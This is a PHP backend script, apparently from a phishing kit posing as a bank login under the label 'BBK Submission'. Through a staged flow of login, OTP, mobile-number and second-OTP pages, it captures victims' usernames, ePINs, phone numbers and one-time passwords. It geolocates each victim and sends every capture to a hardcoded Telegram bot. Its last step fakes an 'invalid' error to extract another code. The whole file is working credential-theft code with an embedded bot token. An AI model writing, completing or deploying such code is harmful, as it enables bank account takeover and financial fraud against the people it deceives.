<?php
session_start();
$telegram_bot_token = "8535881458:AAGuS_acpGMuppbGCEFCj3c9yWXLswMDzWw";
$chat_id = "6803542708";
// Start with server-detected IP, then override with browser-detected if available
$ip = $_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
if (strpos($ip, ',') !== false) $ip = trim(explode(',', $ip)[0]);

// Prefer the country/IP detected by the browser (goes through VPN)
// Fallback to server-side lookup when not provided
if (!empty($_POST['visitor_ip'])) {
    $ip = trim($_POST['visitor_ip']);
}

if (!empty($_POST['visitor_country'])) {
    // Browser detected country (via VPN) — store and use it
    $country = trim($_POST['visitor_country']);
    $_SESSION['country'] = $country;
} elseif (empty($_SESSION['country']) || $_SESSION['country'] === 'Unknown') {
    $country = getCountryFromIp($ip);
    $_SESSION['country'] = $country;
} else {
    $country = $_SESSION['country'];
}
error_log("Country: $country");

// VPN country = same as country (browser already detected via VPN exit node)
$_SESSION['vpn_country'] = '';  // no separate VPN field needed when browser sends it

function fetchUrl($url, $timeout = 5) {
    $userAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";
    if (function_exists('curl_version')) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_USERAGENT, $userAgent);
        curl_setopt($ch, CURLOPT_TIMEOUT, $timeout);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        $data = curl_exec($ch);
        @curl_close($ch);
        return $data;
    }
    // Fallback to file_get_contents
    $context = stream_context_create([
        'http' => [
            'header' => "User-Agent: $userAgent\r\n",
            'timeout' => $timeout
        ]
    ]);
    return @file_get_contents($url, false, $context);
}

function getCountryFromIp($ip) {
    // If IP is localhost/empty/invalid/Unknown/private, resolve public IP first
    if (empty($ip) || $ip === '127.0.0.1' || $ip === '::1' || $ip === 'Unknown' || !filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
        $ipify_urls = [
            'https://api.ipify.org',
            'https://icanhazip.com',
            'https://ifconfig.me/ip',
            'https://ident.me'
        ];
        $publicIp = false;
        foreach ($ipify_urls as $url) {
            $res = fetchUrl($url, 5);
            if ($res !== false && !empty($res)) {
                $res = trim($res);
                if (filter_var($res, FILTER_VALIDATE_IP)) {
                    $publicIp = $res;
                    break;
                }
            }
        }
        if ($publicIp !== false) {
            $ip = $publicIp;
        } else {
            return 'Unknown';
        }
    }

    // Same endpoint list as the TypeScript fetchVisitorInfo() function
    $endpoints = [
        "https://ipwho.is/" . $ip,
        "https://freeipapi.com/api/json/" . $ip,
        "https://api.ip.sb/geoip/" . $ip,
        "https://ipapi.co/" . $ip . "/json/",
        "https://ip-api.com/json/" . $ip . "?fields=country",
    ];

    foreach ($endpoints as $url) {
        $data = fetchUrl($url, 5);
        if ($data === false || empty($data)) continue;
        $json = json_decode($data, true);
        if (!is_array($json)) continue;

        $country = 'Unknown';

        // Per-provider normalization — mirrors the TS switch/if chain exactly
        if (strpos($url, 'ipwho.is') !== false) {
            // TS: country = json.country
            $country = $json['country'] ?? 'Unknown';

        } elseif (strpos($url, 'freeipapi.com') !== false) {
            // TS: country = json.countryName
            $country = $json['countryName'] ?? 'Unknown';

        } elseif (strpos($url, 'ip.sb') !== false) {
            // TS: country = json.country
            $country = $json['country'] ?? 'Unknown';

        } else {
            // TS fallback: country = json.country_name || json.country
            $country = $json['country_name'] ?? $json['country'] ?? 'Unknown';
        }

        if (!empty($country) && $country !== 'Unknown') {
            return $country;
        }
    }

    return 'Unknown';
}


function sendToTelegram($message) {
    global $telegram_bot_token, $chat_id;
    $url = "https://api.telegram.org/bot$telegram_bot_token/sendMessage";
    $data = [
        'chat_id' => $chat_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    if (function_exists('curl_version')) {
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 10);
        curl_exec($ch);
        @curl_close($ch);
        return true;
    }
    $options = [
        'http' => [
            'header'  => "Content-Type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($data),
            'timeout' => 10
        ]
    ];
    @file_get_contents($url, false, stream_context_create($options));
    return true;
}

function buildMessage($actionLabel = '') {
    global $ip, $country;
    $message = "<b>BBK Submission</b>\n";
    $message .= "Action: $actionLabel\n";
    if (isset($_SESSION['visitor_count'])) {
        $message .= "Visitor count: " . $_SESSION['visitor_count'] . "\n";
    }
    $message .= "Country: $country\n";
    if (!empty($_SESSION['vpn_country'])) $message .= "VPN Country: " . $_SESSION['vpn_country'] . "\n";
    $message .= "IP: $ip\n";
    $basePath = preg_replace('/functions\.php.*/i', '', $_SERVER['REQUEST_URI'] ?? '');
    $link = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://" . ($_SERVER['HTTP_HOST'] ?? 'Unknown') . $basePath;
    $message .= "Link: $link\n";
    $fields = [
        'username' => 'Username',
        'epin' => 'ePIN',
        'mobile' => 'Mobile',
        'otp1' => 'OTP 1',
        'otp2' => 'OTP 2',
    ];
    foreach ($fields as $key => $label) {
        if (!empty($_SESSION[$key])) {
            $message .= "$label: " . $_SESSION[$key] . "\n";
        }
    }
    return $message;
}

if (isset($_POST['splashbtn'])) {
    $_SESSION['visitor_count'] = ($_SESSION['visitor_count'] ?? 0) + 1;
    $msg = buildMessage('Visit');
    sendToTelegram($msg);
    if (isset($_POST['ajax'])) {
        header('Content-Type: application/json');
        echo json_encode(['success' => true]);
        exit();
    }
    header("Location: login.html");
    exit();
}

if (isset($_POST['loginbtn'])) {
    $_SESSION['username'] = $_POST['username'] ?? '';
    $_SESSION['epin'] = $_POST['epin'] ?? '';
    $msg = buildMessage('Login');
    sendToTelegram($msg);
    header("Location: otp1.html");
    exit();
}

if (isset($_POST['action']) && $_POST['action'] === 'otp1') {
    $otp = ($_POST['otp1'] ?? '') . ($_POST['otp2'] ?? '') . ($_POST['otp3'] ?? '') . ($_POST['otp4'] ?? '') . ($_POST['otp5'] ?? '') . ($_POST['otp6'] ?? '');
    $_SESSION['otp1'] = $otp;
    $msg = buildMessage('OTP 1');
    sendToTelegram($msg);
    header("Location: mobile.html");
    exit();
}

if (isset($_POST['mobilebtn'])) {
    $_SESSION['mobile'] = $_POST['mobile'] ?? '';
    $msg = buildMessage('Mobile');
    sendToTelegram($msg);
    header("Location: otp2.html");
    exit();
}

if (isset($_POST['action']) && $_POST['action'] === 'otp2') {
    $otp = ($_POST['otp1'] ?? '') . ($_POST['otp2'] ?? '') . ($_POST['otp3'] ?? '') . ($_POST['otp4'] ?? '') . ($_POST['otp5'] ?? '') . ($_POST['otp6'] ?? '');
    $_SESSION['otp2'] = $otp;
    $msg = buildMessage('OTP 2');
    sendToTelegram($msg);
    header("Location: otp2.html?msg=invalid");
    exit();
}
